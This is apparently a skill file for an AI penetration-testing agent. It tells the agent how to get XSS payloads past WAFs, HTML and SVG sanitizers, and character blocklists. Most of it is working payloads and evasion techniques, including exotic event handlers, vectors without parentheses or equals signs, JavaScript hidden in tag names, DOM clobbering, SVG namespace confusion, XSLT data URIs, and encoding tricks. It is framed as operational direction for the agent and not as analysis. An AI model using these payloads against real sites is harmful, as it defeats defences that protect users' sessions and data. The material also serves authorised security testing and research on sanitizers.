---
name: xss-filter-evasion
description: "Bypass WAFs, tag/attribute blocklists, HTML sanitizers, SVG sanitizers, and parser-based filters when standard XSS payloads fail. Use for mutation XSS, sanitizer bypasses, constrained characters, exotic events, and browser/parser discrepancies."
---

# XSS filter and sanitizer evasion

When a payload is blocked or altered, determine **what layer** is blocking it
(WAF, application blocklist, HTML sanitizer, CSP, browser parser) and exploit
the gap between what that layer sees and what the browser actually parses.

Related skills: `xss-context-payloads`, `xss-finding`, `csp-bypass`,
`client-side-template-injection`, `css-injection`.

## 1. Diagnose the filter

Inject a probe containing the characters `'"<>\` and `&`, plus a marker. Inspect
what survives and how it is encoded:

- Is the raw response encoded, stripped, escaped, or dropped?
- Does the live DOM differ from the raw response? (mutation XSS)
- Are tags filtered by name, attributes by name, event handlers by prefix,
  URLs by scheme, or characters by blocklist?
- Is a WAF rejecting the request (status/block page) or is the app sanitizing?
- Is the page still protected by CSP after the filter? (cross-link `csp-bypass`)

Send one character/feature at a time. Do not assume a blocklist covers a new
element, event, namespace, or encoding.

## 2. Tag, attribute, and event bypasses

- Any element can be made focusable: `<xss onfocus=alert(1) autofocus tabindex=1>`
  (use a custom tag if normal tags are blocked).
- Use exotic/less-known events:
  - `oncontentvisibilityautostatechange` with `style="content-visibility:auto"`
  - `onbeforetoggle` / `ontoggle` with `popover` and `popovertarget` (requires
    click; works on hidden inputs and meta tags, especially with duplicate ids)
  - `onpointercancel`, `onwebkitmouseforce*`,
    `onwebkitplaybacktargetavailabilitychanged`
  - `onanimationstart`, `onbegin`, `onend`, `onrepeat` on SVG animation elements
- Use tags that execute automatically: `img src=x onerror=...`,
  `svg onload=...`, `video><source onerror=...`,
  `details open ontoggle=...`, `iframe srcdoc=...`,
  `<object data=javascript:...>`, `<embed src=javascript:...>`.
- Custom tag names can carry JavaScript: see "tag-name abuse" below.
- If `href` is blocked, try `xlink:href` in SVG, `formaction`, `action`,
  `src`, `data`, `poster`, `background`, `srcdoc`, or `javascript:` in a
  permitted attribute.
- If event handlers are blocked entirely, look for non-handler gadgets:
  `javascript:` URL on a clickable element, `<iframe srcdoc>`, `<object>`,
  `<embed>`, SVG animation of `href`, SVG `<use>`, `meta refresh`, form
  hijacking (cross-link `csp-bypass`/`xss-exploitation`), or DOM clobbering.

## 3. Character and keyword restrictions

- **HTML entities in attributes**: the browser HTML-decodes event handler
  values before JS runs. If `'` or `"` is blocked, use `&apos;`, `&#x27;`,
  `&quot;`, `&#x22;`.
- **JS escapes**: use `\u0061lert(1)` or template literals; note HTML-encoding
  can be decoded before JS parsing.
- **No parentheses**: `onerror=alert;throw 1`, `throw onerror=alert,1`,
  `setTimeout` with a string, `location=...`, `new Function(...)`, or research
  vectors using event conversion/`toString`:
  - `<svg/onload=Event.prototype.toString=onload;onpageshow=alert;return+1>`
  - `<svg/onload=return{}.__proto__.toString=onload,onpageshow=alert,1>`
- **No `=` / no whitespace / no `/`**: `innerHTML` + `<selectedcontent>` + SVG
  `<script>` (Safari 27.2; Chrome 153 changed behavior). This is a
  mutation/cloning bypass, not a general vector — see the 2026 research.
- **No quotes**: build strings with `String.fromCharCode(...)`,
  `fromCharCode(0x10000+...)` unicode overflow, template literals, or read
  strings from `id`/`name`/`localName`.
- **Unicode/codepoint overflows**: servers that store code points in a byte or
  truncate integers may turn `&#x10000000000000061;` into `a`, while the
  browser converts out-of-range code points to U+FFFD. This creates parser
  disagreement and can evade WAF/blocklist inspection. Also
  `String.fromCharCode(0x10000 + code)` wraps to the low 16 bits in JS.
- **Encoding layers**: double URL-encode, HTML-encode, Unicode-escape, use
  charset differences (`Content-Type: ...; charset=ISO-2022-JP`), or exploit
  backslash/quote escaping mistakes (`\';alert(1)//` where `'` is escaped but
  `\` is not).

## 4. Sanitizer and parser differentials

Sanitizers must predict how a browser parses their output. Find cases where
their parser, tree builder, serializer, or normalization differs from the
browser.

### HTML sanitizer techniques (2026 research)

- **DOM clobbering native functions**: `<img name=getElementById>` or
  `<form name=querySelector>` can shadow `document.getElementById` etc. in the
  host page. One anchor can create a collection via parser reconstruction:
  `<p><a name=y id=x href="javascript:alert(1)">First</p>Second` -> two anchors
  with id `x`, so `x.y` is the anchor and stringifies to its `href`.
- **Label jacking**: `<label for=target>Click me</label>` can trigger clicks on
  an element outside the sanitized content that has that id.
- **Entity overflow**: huge hex entities overflow sanitizer integers but not
  browsers (e.g. `&#x10000000000000061;` -> `a` in the sanitizer, replacement
  char in the browser); oversized values can crash AntiSamy.
- **Self-closing textarea confusion**: sanitizer serializes
  `<textarea></textarea>` as `<textarea/>`; the browser ignores the slash and
  treats following content as textarea text. Pair with another allowed
  injection such as `<img title="</textarea><img src onerror=alert(1)>">`.
- **Comment mutation**: conditional comments or comment serializers that strip
  IE directives can produce `--!>` or `---!>` closings the sanitizer does not
  recognize as a close, releasing HTML it thought was inside a comment.
- **Namespace / encoding quirks**: `<math><svg><annotation-xml encoding=text&#x0f;html>`
  (Safari treats 0x0F like `/`), or `&#x0b;` like `+`, making the sanitizer
  parse foreign content while the browser switches to HTML.
- **Mutation XSS with marker processing instructions**:
  `<template for="x">` streams into `<?marker name="x"?>`; when the marker is
  inside MathML/SVG, content that the sanitizer thought was raw text (e.g.
  inside `<style>`) becomes live HTML in the target context.
- **contenteditable paste exfiltration**: allowing `contenteditable` lets a
  victim paste CSS/HTML that exfiltrates tokens; treat as dangerous.

### SVG sanitizer techniques (2026 research)

- Namespace confusion: `<svg xmlns=...><frame xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(1)"/>`
  or an XHTML `<iframe srcdoc=...>` inside SVG.
- `<foreignObject>` camel-case mismatch: sanitizer checks
  `querySelectorAll('foreignobject')` but browser creates `foreignObject`.
- Nested `<svg onload=...>` inside SVG.
- SVG animation of URLs:
  `<a><animate attributeName=href values="JavaScript:alert(1)"/></a>`
  and Safari-specific `<animateTransform attributeName=href ... values="XXX;javascript:alert(1)//">`.
- Self-contained XSLT in XML:
  `<?xml-stylesheet type="text/xsl" href="data:text/xsl;base64,..."?>`
  can output an HTML `<script>` in the document origin (deprecated/removal
  scheduled around Nov 2026; browser-dependent).
- Safari `<use href="image.gif#x">` can import a GIF as SVG and fire HTML
  handlers inside it; useful against SVG sanitizers that allow `<use>` and
  separate image uploads.
- Response `Link: <data:...>; rel="stylesheet"; type="text/xsl"` can trigger
  XSLT in Firefox even with a harmless XML body (cross-link
  `xss-header-and-cache`).

### Tag-name abuse (2026 research)

Browsers are lenient about tag names. A tag name is lowercased in `localName`,
so JavaScript can be hidden in the tag name itself:

```html
<alert(1) onfocus="attributes[0].value=localName,new onfocus" autofocus tabindex=1>
<JAVASCRIPT:ALERT(1) onfocus=location=localName autofocus tabindex=1>
<ALERT(1) onfocus="getAttributeNode('onfocus').value=localName,onfocus()" autofocus tabindex=1>
<ALERT(1) onfocus="event=localName;part=onfocus,onfocus=Function,eval(part[1])()" tabindex=1 autofocus>
<alert<img title=" src onerror=alert(1)> " onfocus=innerHTML=localName+attributes[0].value tabindex=1 autofocus>
```

Variants use `contenteditable`, `setHTMLUnsafe`, `classList`, `part`,
`attributes[0].textContent`, `attributes[0].nodeValue`, and line/paragraph
separator characters in tag names. This bypasses WAFs that only inspect
attribute values and blocklists that miss arbitrary tag names.

### `innerHTML` without `=`

```html
<select><selectedcontent></selectedcontent><option><svg><script>alert(1)</script>
```

(When embedding that HTML in a JS template string, escape the closing tag as
`<\/script>`.) Requires cloning by `<selectedcontent>` and SVG-namespace script. Works in
Safari 27.2; Chrome 153 patched the execution of cloned SVG scripts. Test which
browser the target/victim uses. The same research found vectors with no
whitespace, `/`, or `=` by using `<select><button><selectedcontent><button><option><svg><script>...`.

## 5. WAF-specific bypass mindset

- Try HTTP parameter pollution, duplicate params, JSON/multipart/form encodings,
  path/header/cookie injection, and different content types.
- Try alternate tags/events/attributes, case changes, comments inside tags,
  null bytes/overlong encodings, Unicode normalization, and double encoding.
- Check whether the WAF inspects the raw request while the browser decodes it.
- Use a payload that avoids the blocked tokens entirely rather than fighting
  the regex (e.g. tag-name `localName` trick, no-`=` selectedcontent, `throw`
  without parentheses).
- Always verify in a real browser: a WAF bypass that the browser still parses
  as inert text is not XSS.

## 6. Research references

- *HyperText Mischief Language* (2026) — HTML sanitizer bypasses, entity
  overflow, comment mutation, Safari encoding quirks, mXSS with markers.
- *Scalable Vector Grief* (2026) — SVG sanitizer bypasses, XSLT, Link header,
  Safari `<use>` GIF import.
- *What's in a tag name? JavaScript, apparently* (2026) — tag-name JS.
- *Achieving the impossible: XSS in innerHTML without equals* (2026).
- *XSS golfing with AI* (2026) — no-parentheses/whitespace/quotes vectors.
- *New exotic events in the XSS cheat sheet* (2024) and the PortSwigger XSS
  cheat sheet for tag/event coverage.
